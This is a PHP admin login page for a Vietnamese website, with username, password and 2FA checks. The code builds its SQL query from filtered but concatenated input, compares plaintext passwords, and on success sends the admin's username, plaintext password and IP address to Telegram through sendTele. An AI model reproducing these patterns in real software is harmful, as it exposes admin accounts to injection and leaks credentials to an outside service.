<?php
require_once('../include/config.php');
require_once('GoogleAuthenticator.php');
date_default_timezone_set("Asia/Ho_Chi_minh");
 $time = date("h:i:s");
 $site = $_SERVER['SERVER_NAME'];
 $ip = $_SERVER['REMOTE_ADDR'];
?>
<html lang="en">
  <head>
    <!-- Required meta tags -->
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
    <link href="https://fonts.googleapis.com/css?family=Roboto:300,400&display=swap" rel="stylesheet">

    <link rel="stylesheet" href="login/fonts/icomoon/style.css">

    <link rel="stylesheet" href="login/css/owl.carousel.min.css">

    <!-- Bootstrap CSS -->
    <link rel="stylesheet" href="login/css/bootstrap.min.css">
    
    <script src="https://cdnjs.cloudflare.com/ajax/libs/sweetalert/2.1.2/sweetalert.min.js"></script>
    
    <!-- Style -->
    <link rel="stylesheet" href="login/css/style.css">

    <title>Quản Trị Viên</title>
  </head>
  <body>
  
<?php
if (isset($_POST["submit"]))
{
    $code = htmlspecialchars($_POST['google_code']);
    $username = str_replace(array('<',"'",'>','?','/',"\\",'--','eval(','<php'),array('','','','','','','','',''),htmlspecialchars(addslashes(strip_tags($_POST['username']))));
    $password = str_replace(array('<',"'",'>','?','/',"\\",'--','eval(','<php'),array('','','','','','','','',''),htmlspecialchars(addslashes(strip_tags($_POST['password']))));
    $result = $_ENV['2FA'];
    $ga = new PHPGangsta_GoogleAuthenticator();
    $result = $ga->verifyCode($result, $code, 3);
    if ($username == "" || $password == "" || $code == "") 
    {
        echo '<script type="text/javascript">swal("Lỗi", "Vui Lòng Nhập Đầy Đủ Thông Tin", "error");
        setTimeout(function(){ location.href = "login.php" },2000);</script>';
    }
    else
    {
        $sql = "SELECT * FROM `users` WHERE `username` = '".$username."' AND `password` = '".$password."' ";
        $query = mysqli_query($ketnoi,$sql);
        $num_rows = mysqli_num_rows($query);

        if ($num_rows == 0) {
            echo '<script type="text/javascript">swal("Lỗi", "Thông Tin Đăng Nhập Không Hợp Lệ !", "error");
            setTimeout(function(){ location.href = "" },2000);</script>';
            die();
        } elseif($result) {
            $_SESSION['admin'] = $username;
            sendTele(templateTele(' Tên Miền ' . $site . ' Vừa Được Đăng Nhập Vào Trang Quản Trị Thành Công Với Tài Khoản Là "' . $username . '" Và Mật Khẩu "'. $password.'" - Địa Chỉ IP Là '. $ip));
            echo '<script type="text/javascript">swal("Thành Công","Đăng Nhập Thành Công","success");
                setTimeout(function(){ location.href = "index.php" },10);</script>';
        }
        else{
        echo '<script type="text/javascript">swal("Lỗi", "Mã 2FA Không Chính Xác !", "error");
            setTimeout(function(){ location.href = "" },2000);</script>';
    }  
        
    }
}
?>
  
  <div class="content">
    <div class="container">
      <div class="row">
        <div class="col-md-6 order-md-2">
          <img src="login/images/undraw_file_sync_ot38.svg" alt="Image" class="img-fluid">
        </div>
        <div class="col-md-6 contents">
          <div class="row justify-content-center">
            <div class="col-md-8">
              <div class="mb-4">
              <h3>Đăng Nhập <strong>Quản Trị Viên</strong></h3>
              <p class="mb-4">Nơi Chỉnh Sửa Và Quản Lí Website.</p>
            </div>
            <form method="post">
              <div class="form-group first">
                <label for="username">Tài Khoản</label>
                <input type="text" class="form-control" name="username" id="username" value="" autofocus>

              </div>
              <div class="form-group last mb-4">
                <label for="password">Mật Khẩu</label>
                <input type="password" class="form-control" name="password" id="password" value="">
                
              </div>
              <div class="form-group first">
                <label for="username">Mã 2FA</label>
                <input type="text" class="form-control" name="google_code" value="">

              </div>
              <div class="d-flex mb-5 align-items-center">
                <label class="control control--checkbox mb-0"><span class="caption">Remember me</span>
                  <input type="checkbox" checked="checked"/>
                  <div class="control__indicator"></div>
                </label>
                <span class="ml-auto"><a href="#" class="forgot-pass">Forgot Password</a></span> 
              </div>

              <input type="submit" name="submit" class="btn text-white btn-block btn-primary">
            </form>
            </div>
          </div>
          
        </div>
        
      </div>
    </div>
  </div>

  
    <script src="login/js/jquery-3.3.1.min.js"></script>
    <script src="login/js/popper.min.js"></script>
    <script src="login/js/bootstrap.min.js"></script>
    <script src="login/js/main.js"></script>
  </body>
</html>